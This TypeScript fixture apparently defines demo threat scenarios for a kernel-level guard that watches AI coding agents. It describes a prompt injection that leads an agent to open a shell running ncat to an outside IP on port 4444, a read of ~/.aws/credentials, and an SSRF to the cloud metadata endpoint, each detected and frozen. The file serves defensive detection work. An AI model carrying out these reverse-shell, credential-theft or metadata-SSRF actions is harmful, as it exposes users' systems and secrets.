export interface ThreatScenario {
  id: string
  label: string
  agent: string
  policyId: string
  hook: string
  mitre: string
  riskScore: number
  node: string
  lineage: string
  sanitizedNote: string
  actionKind: string
  actionSubject: string
  payloadHash: string
  challengeHex: string
  auditEntryHash: string
}

export const AI_GUARD_SCENARIOS: ThreatScenario[] = [
  {
    id: 'shell-escape',
    label: 'Prompt Injection → Shell',
    agent: 'claude-code (pid 4812)',
    policyId: 'ai-agent-shell-escape',
    hook: 'security_bprm_check',
    mitre: 'T1059.004',
    riskScore: 94,
    node: 'ai-gpu-eu-01',
    lineage: 'claude-code (4812) -> /bin/sh (4899) -> /usr/bin/ncat 198.51.100.77 4444',
    sanitizedNote: 'Raw argv passed through printable(); prompt text quarantined as untrusted input.',
    actionKind: 'freeze-process',
    actionSubject: 'ai-gpu-eu-01:pid=4899 (SIGSTOP forensic freeze)',
    payloadHash: 'sha256:9f3c7e1a4b2d80c5e713f0a29c4d6e81',
    challengeHex: '4e8a9c120b7f6e3a5d1c8b90f24e7a61',
    auditEntryHash: 'sha256:c1d84e90a7f53b120e4a8d96f3c21b7e',
  },
  {
    id: 'cred-harvest',
    label: '~/.aws Credential Read',
    agent: 'cursor-agent (pid 7204)',
    policyId: 'ai-agent-credential-read',
    hook: 'security_file_open',
    mitre: 'T1552.001',
    riskScore: 89,
    node: 'ci-runner-04',
    lineage: 'cursor-agent (7204) -> python3 (7241) -> open("/home/deploy/.aws/credentials", O_RDONLY)',
    sanitizedNote: 'Ring 0 LSM file_open hook fired before any user-space wrapper could log or redact.',
    actionKind: 'enforce-policy',
    actionSubject: 'ai-agent-credential-read -> enforce (monitor-proven)',
    payloadHash: 'sha256:4a1e8f09c3b62d77a5e2f9081b6c3d45',
    challengeHex: '8b2f4d91a03e7c65f192d4e80a7b3c54',
    auditEntryHash: 'sha256:7f2a19d4e8c03b6591a4d7e20c8b5f13',
  },
  {
    id: 'imds-ssrf',
    label: 'Cloud IMDS SSRF',
    agent: 'mcp-server-fetch (pid 9102)',
    policyId: 'ai-agent-imds-ssrf',
    hook: 'tcp_connect',
    mitre: 'T1552.005',
    riskScore: 91,
    node: 'prod-k8s-eu-02',
    lineage: 'mcp-server-fetch (9102) -> tcp_connect 169.254.169.254:80 (/latest/meta-data/iam)',
    sanitizedNote: 'Detected in kernel TCP stack regardless of TLS wrapper, proxy header, or LLM reasoning.',
    actionKind: 'freeze-process',
    actionSubject: 'prod-k8s-eu-02:pid=9102 (SIGSTOP forensic freeze)',
    payloadHash: 'sha256:7c8d2b54e1a90f36b8d1c4e72a905f18',
    challengeHex: '2c7e9a41d85b0f36e4a1c9d27b508f63',
    auditEntryHash: 'sha256:3e9b5c71d2a40f86c1e9b4a72d503f91',
  },
]
